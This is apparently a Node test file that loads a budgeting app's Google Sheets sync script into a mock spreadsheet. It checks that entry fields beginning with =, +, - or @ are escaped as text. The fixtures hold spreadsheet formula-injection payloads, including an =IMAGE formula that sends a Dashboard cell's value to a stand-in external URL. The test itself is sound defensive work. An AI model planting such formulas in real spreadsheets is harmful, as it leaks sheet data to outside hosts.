// 1.22 fixes, group 5 (the Node half of f122_g5.py): the sheet script (Code.gs) against a mock Google Sheet, in the style of gsviews.js.
//   B116 text that starts like a formula (= + - @) stays text in the Log tab, as the Buckets tab already does
// Run: node tests/f122_g5.js (from the repo folder or the tests folder)
const fs = require('fs'), path = require('path'), crypto = require('crypto');
const ROOT = path.join(__dirname, '..');
let fails = 0;
const check = (name, ok, got) => { if (ok) console.log('ok  ', name); else { fails++; console.log('FAIL', name, '|', JSON.stringify(got)); } };

let props = {};
function makeSheet(name) {
  const sh = { name, cells: {}, meta: [], getLastRow: () => Math.max(1, ...Object.keys(sh.cells).map(k => +k.split(',')[0])),
    clear() { sh.cells = {}; }, addDeveloperMetadata(k) { sh.meta.push({ getKey: () => k }); }, getDeveloperMetadata: () => sh.meta,
    setFrozenRows() {}, setHiddenGridlines() {}, setColumnWidth() {}, deleteRow() {},
    getRange(r, c, nr, nc) { const rng = {
      setValues(v) { v.forEach((row, i) => row.forEach((x, j) => { sh.cells[(r + i) + ',' + (c + j)] = x; })); return rng; },
      setValue(x) { sh.cells[r + ',' + c] = x; return rng; },
      getValues() { return [...Array(nr || 1)].map((_, i) => [...Array(nc || 1)].map((_, j) => sh.cells[(r + i) + ',' + (c + j)] ?? '')); },
      setBackgrounds() { return rng; }, setBackground() { return rng; }, setFontColor() { return rng; }, setFontWeight() { return rng; }, setWrap() { return rng; }, setVerticalAlignment() { return rng; } }; return rng; } };
  return sh;
}
const sheets = { Log: makeSheet('Log'), Dashboard: makeSheet('Dashboard'), People: makeSheet('People') };
global.SpreadsheetApp = { getActive: () => ({ getSheetByName: n => sheets[n] || null, getNumSheets: () => Object.keys(sheets).length, insertSheet: n => (sheets[n] = makeSheet(n)) }) };
global.LockService = { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) };
global.ContentService = { createTextOutput: s => ({ setMimeType() { return s; } }), MimeType: { JSON: 1 } };
global.PropertiesService = { getScriptProperties: () => ({ getProperty: k => props[k], setProperty: (k, v) => props[k] = v, deleteProperty: k => delete props[k] }) };
global.Utilities = { base64Encode: b => Buffer.from(b).toString('base64'), computeDigest: (a, s) => [...crypto.createHash('md5').update(s, 'utf8').digest()], DigestAlgorithm: { MD5: 'md5' }, Charset: { UTF_8: 'utf8' } };
(0, eval)(fs.readFileSync(path.join(ROOT, 'google-sheet', 'Code.gs'), 'utf8') + ';globalThis.doPost=doPost;globalThis.doGet=doGet;');
const XT = globalThis.XT;
const P = b => JSON.parse(doPost({ postData: { contents: JSON.stringify(b) } }));

/* ---------- B116 ---------- */
{
  const e1 = { id: 'e1', date: '2026-09-08', type: 'expense', amount: 1920, currency: 'INR', bucket: 'personal', sub: '+Snacks', title: '=IMAGE("https://example.invalid/x.png?"&Dashboard!B3)', note: '@SUM(1)', person: '=HYPERLINK("https://example.invalid";"Priya")', raw: '', createdAt: 1 };
  const e2 = { id: 'e2', date: '2026-09-09', type: 'expense', amount: 300, currency: 'INR', bucket: 'personal', sub: null, title: 'Chai', note: 'a - b', person: null, raw: '', createdAt: 2 };
  const r = P({ ops: [{ op: 'upsert', id: 'e1', row: XT.toRow(e1) }, { op: 'upsert', id: 'e2', row: XT.toRow(e2) }] });
  const L = sheets.Log.cells;
  check('B116 the sync is applied', r.ok && r.applied === 2, r);
  check('B116 a Title that starts with = is written as text (apostrophe)', L['2,11'] === "'" + e1.title, L['2,11']);
  check('B116 …and a Person, Sub-bucket and Note that start with = + @', L['2,10'] === "'" + e1.person && L['2,6'] === "'+Snacks" && L['2,12'] === "'@SUM(1)", [L['2,10'], L['2,6'], L['2,12']]);
  check('B116 …the amount stays a number and plain text stays as it is', L['2,7'] === 1920 && L['3,11'] === 'Chai' && L['3,12'] === 'a - b' && L['2,1'] === 'e1', [L['2,7'], L['3,11'], L['3,12'], L['2,1']]);
  check('B116 …the Data column keeps the exact entry, so the app gets its own text back', JSON.parse(L['2,18']).title === e1.title, L['2,18']);
  const already = XT.toRow(e1).map((x, i) => i > 0 && typeof x === 'string' && /^[=+\-@]/.test(x) ? "'" + x : x); // what 1.22's app sends
  P({ ops: [{ op: 'upsert', id: 'e1', row: already }] });
  check('B116 a row the app already protected gets no second apostrophe', L['2,11'] === "'" + e1.title && sheets.Log.getLastRow() === 3, [L['2,11'], sheets.Log.getLastRow()]);
  const pulled = JSON.parse(doGet({ parameter: { pull: 1 } }));
  check('B116 a pull gives back the entry text unchanged', pulled.entries.find(x => x.id === 'e1').title === e1.title, pulled.entries.map(x => x.title));
}

console.log(fails ? `${fails} FAILED` : 'all passed');
process.exit(fails ? 1 : 0);
